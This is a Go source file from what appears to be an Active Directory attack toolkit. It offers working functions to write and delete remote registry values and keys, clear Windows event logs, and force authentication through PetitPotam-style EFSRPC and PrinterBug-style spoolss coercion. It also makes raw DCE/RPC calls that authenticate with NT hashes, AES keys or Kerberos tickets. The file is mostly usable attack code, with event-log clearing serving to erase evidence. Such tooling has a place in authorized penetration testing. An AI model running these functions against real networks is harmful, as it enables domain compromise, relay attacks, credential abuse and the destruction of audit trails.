package rpc

import (
	"encoding/hex"
	"fmt"
	"strings"
	"time"

	adkerb "github.com/Ganron007/AD-IOE/internal/adapters/kerberos/auth"
	winspool "github.com/TheManticoreProject/Manticore/network/dcerpc/interfaces/12345678-1234-abcd-ef00-0123456789ab/1.0"
	winspoolfunctions "github.com/TheManticoreProject/Manticore/network/dcerpc/interfaces/12345678-1234-abcd-ef00-0123456789ab/1.0/functions"
	efsiface "github.com/TheManticoreProject/Manticore/network/dcerpc/interfaces/c681d488-d850-11d0-8c52-00c04fd90f7e/1.0"
	efsfunctions "github.com/TheManticoreProject/Manticore/network/dcerpc/interfaces/c681d488-d850-11d0-8c52-00c04fd90f7e/1.0/functions"
	even6 "github.com/TheManticoreProject/Manticore/network/dcerpc/interfaces/f6beaff7-1e19-4fbb-9f8f-b89e2018337c/1.0"
	even6functions "github.com/TheManticoreProject/Manticore/network/dcerpc/interfaces/f6beaff7-1e19-4fbb-9f8f-b89e2018337c/1.0/functions"
	ms_rrp "github.com/TheManticoreProject/Manticore/network/dcerpc/ms-protocols/ms-rrp"
	"github.com/TheManticoreProject/Manticore/network/dcerpc/ms-protocols/msproto"
	"github.com/TheManticoreProject/Manticore/network/dcerpc/ndr"
	"github.com/TheManticoreProject/Manticore/network/dcerpc/syntax"
	"github.com/TheManticoreProject/Manticore/network/dcerpc/v5/pdu"
	kerberosv5 "github.com/TheManticoreProject/Manticore/network/kerberos/v5"
	"github.com/TheManticoreProject/Manticore/windows/credentials"
	"github.com/TheManticoreProject/Manticore/windows/guid"
	mseven6 "github.com/TheManticoreProject/Manticore/windows/protocols/ms-even6"
	msrprn "github.com/TheManticoreProject/Manticore/windows/protocols/ms-rprn"
)

// RegistrySet writes one remote registry value.
func RegistrySet(opts HostOpsOptions, path, name string, valueType uint32, data []byte) error {
	c, err := smbIPCDial(opts)
	if err != nil {
		return err
	}
	defer c.TreeDisconnect()
	defer c.Disconnect()
	reg := ms_rrp.New(c)
	if err := reg.Connect(); err != nil {
		return fmt.Errorf("rpc: connect winreg: %w", err)
	}
	defer reg.Close()
	if err := reg.SetValueByPath(path, name, ms_rrp.RegistryValue{Type: valueType, Data: data}); err != nil {
		return fmt.Errorf("rpc: set registry value: %w", err)
	}
	return nil
}

// RegistryDeleteValue removes one remote registry value.
func RegistryDeleteValue(opts HostOpsOptions, path, name string) error {
	c, err := smbIPCDial(opts)
	if err != nil {
		return err
	}
	defer c.TreeDisconnect()
	defer c.Disconnect()
	reg := ms_rrp.New(c)
	if err := reg.Connect(); err != nil {
		return fmt.Errorf("rpc: connect winreg: %w", err)
	}
	defer reg.Close()
	if err := reg.DeleteValueByPath(path, name); err != nil {
		return fmt.Errorf("rpc: delete registry value: %w", err)
	}
	return nil
}

// RegistryCreateKey creates a remote registry key.
func RegistryCreateKey(opts HostOpsOptions, path string) error {
	c, err := smbIPCDial(opts)
	if err != nil {
		return err
	}
	defer c.TreeDisconnect()
	defer c.Disconnect()
	reg := ms_rrp.New(c)
	if err := reg.Connect(); err != nil {
		return fmt.Errorf("rpc: connect winreg: %w", err)
	}
	defer reg.Close()
	h, _, err := reg.CreateKeyByPath(path, 0x20006)
	if err != nil {
		return fmt.Errorf("rpc: create registry key: %w", err)
	}
	_, _ = reg.BaseRegCloseKey(h)
	return nil
}

// RegistryDeleteKey removes a remote registry key.
func RegistryDeleteKey(opts HostOpsOptions, path string) error {
	c, err := smbIPCDial(opts)
	if err != nil {
		return err
	}
	defer c.TreeDisconnect()
	defer c.Disconnect()
	reg := ms_rrp.New(c)
	if err := reg.Connect(); err != nil {
		return fmt.Errorf("rpc: connect winreg: %w", err)
	}
	defer reg.Close()
	if err := reg.DeleteKeyByPath(path); err != nil {
		return fmt.Errorf("rpc: delete registry key: %w", err)
	}
	return nil
}

// ClearEventLog clears a Windows event channel via MS-EVEN6.
func ClearEventLog(opts HostOpsOptions, channel, backupPath string) error {
	return withPipe(opts, even6.PipeName, even6.SyntaxID(), func(rpc ndr.Invoker) error {
		control, err := even6functions.EvtRpcRegisterControllableOperation(rpc)
		if err != nil {
			return err
		}
		defer even6functions.EvtRpcClose(rpc, mseven6.CONTEXT_HANDLE(control))
		ch := ndr.WSTR(channel)
		var backup *ndr.WSTR
		if strings.TrimSpace(backupPath) != "" {
			v := ndr.WSTR(backupPath)
			backup = &v
		}
		_, err = even6functions.EvtRpcClearLog(rpc, control, ch, backup, 0)
		return err
	})
}

// CoerceEFS opens a UNC path through EFSRPC (PetitPotam-style coercion).
func CoerceEFS(opts HostOpsOptions, uncPath string) error {
	return withPipe(opts, efsiface.PipeName, efsiface.SyntaxID(), func(rpc ndr.Invoker) error {
		handle, err := efsfunctions.EfsRpcOpenFileRaw(rpc, ndr.WSTR(uncPath), 0)
		if err != nil {
			return err
		}
		_, err = efsfunctions.EfsRpcCloseRaw(rpc, handle)
		return err
	})
}

// CoerceSpoolss opens a printer path and subscribes to change notifications
// through spoolss (PrinterBug-style coercion).
func CoerceSpoolss(opts HostOpsOptions, printerPath string) error {
	return withPipe(opts, winspool.PipeName, winspool.SyntaxID(), func(rpc ndr.Invoker) error {
		printer := ndr.WSTR(printerPath)
		handle, err := winspoolfunctions.RpcOpenPrinter(rpc, &printer, nil, msrprn.DEVMODE_CONTAINER{}, 0)
		if err != nil {
			return err
		}
		_, err = winspoolfunctions.RpcRemoteFindFirstPrinterChangeNotification(rpc, handle, 0, 0, nil, 0, 0, nil)
		return err
	})
}

// InvokeRaw calls an arbitrary DCE/RPC opnum with an opaque NDR stub over an
// SMB named pipe. It is the expert-only escape hatch used by `winops rpc call`.
func InvokeRaw(opts HostOpsOptions, uuid string, major, minor uint16, pipe string, opnum uint16, stub []byte) ([]byte, error) {
	return InvokeRawTransport(opts, "smb", uuid, major, minor, pipe, opnum, stub)
}

// InvokeRawTransport calls an arbitrary DCE/RPC opnum over either an SMB named
// pipe ("smb", the default) or ncacn_ip_tcp ("tcp"). For TCP, opts.Host must
// be the policy-pinned address and opts.Port the approved numeric TCP port.
func InvokeRawTransport(opts HostOpsOptions, transportName, uuid string, major, minor uint16, pipe string, opnum uint16, stub []byte) ([]byte, error) {
	g, err := guid.FromFormatD(strings.TrimSpace(uuid))
	if err != nil {
		return nil, fmt.Errorf("rpc: invalid interface UUID: %w", err)
	}
	sid := syntax.SyntaxID{UUID: *g, MajorVersion: major, MinorVersion: minor}
	switch strings.ToLower(strings.TrimSpace(transportName)) {
	case "", "smb":
		if strings.TrimSpace(pipe) == "" {
			return nil, fmt.Errorf("rpc: named pipe is required for SMB raw RPC")
		}
		c, err := smbIPCDial(opts)
		if err != nil {
			return nil, err
		}
		defer c.TreeDisconnect()
		defer c.Disconnect()
		rpcClient, done, err := msproto.NewPipeBinder(c, pipe).Bind(sid)
		if err != nil {
			return nil, err
		}
		defer done()
		return rpcClient.Call(opnum, stub)
	case "tcp":
		if strings.TrimSpace(opts.Host) == "" || opts.Port <= 0 || opts.Port > 65535 {
			return nil, fmt.Errorf("rpc: ncacn_ip_tcp raw RPC requires an approved target host and explicit TCP port")
		}
		var binder *msproto.TCPBinder
		if opts.Kerberos {
			realm := strings.ToUpper(strings.TrimSpace(opts.Realm))
			if realm == "" {
				realm = strings.ToUpper(strings.TrimSpace(opts.Domain))
			}
			kdc := strings.TrimSpace(opts.KDC)
			if kdc == "" {
				if strings.TrimSpace(opts.ServerName) != "" {
					kdc = strings.TrimSpace(opts.ServerName)
				} else {
					kdc = opts.Host
				}
			}
			kc, kerr := adkerb.BuildClient(adkerb.ClientOptions{
				Username: opts.User, Realm: realm, KDC: kdc,
				Password: opts.Password, NTHashHex: opts.Hashes, AESKeyHex: opts.AESKey,
				KeytabPath: opts.Keytab, CCachePath: opts.CCache, KirbiPath: opts.Kirbi,
				RealmKDCs: opts.RealmKDCs, KDCResolver: adkerb.PinnedKDCResolver(realm, kdc, opts.RealmKDCs),
			})
			if kerr != nil {
				return nil, fmt.Errorf("rpc: kerberos: %w", kerr)
			}
			spn := strings.TrimSpace(opts.SPN)
			if spn == "" {
				targetName := strings.TrimSpace(opts.ServerName)
				if targetName == "" {
					targetName = opts.Host
				}
				spn = "host/" + targetName
			}
			binder = newKerberosTCPBinder(opts.Host, opts.Port, kc, spn)
		} else {
			creds, cerr := credentials.NewCredentials(opts.Domain, opts.User, opts.Password, opts.Hashes)
			if cerr != nil {
				return nil, fmt.Errorf("rpc: credentials: %w", cerr)
			}
			binder = msproto.NewTCPBinder(opts.Host, opts.Port, creds, 10*time.Second)
		}
		rpcClient, done, err := binder.Bind(sid)
		if err != nil {
			return nil, err
		}
		defer done()
		return rpcClient.Call(opnum, stub)
	default:
		return nil, fmt.Errorf("rpc: unsupported raw RPC transport %q (valid: smb, tcp)", transportName)
	}
}

// newKerberosTCPBinder builds the Kerberos ncacn_ip_tcp binder. DCE/RPC
// Kerberos authentication requires an explicit non-zero auth level; packet
// privacy matches msproto.NewTCPBinder's NTLM default and Manticore's
// SetAuthKerberos expectation.
func newKerberosTCPBinder(host string, port int, kc *kerberosv5.KerberosClient, spn string) *msproto.TCPBinder {
	return &msproto.TCPBinder{
		Host:      host,
		Port:      port,
		Timeout:   10 * time.Second,
		AuthLevel: pdu.AuthLevelPktPrivacy,
		Kerberos:  kc,
		SPN:       spn,
	}
}

// StubHex decodes a command-line hex stub.
func StubHex(value string) ([]byte, error) {
	return hex.DecodeString(strings.TrimSpace(value))
}
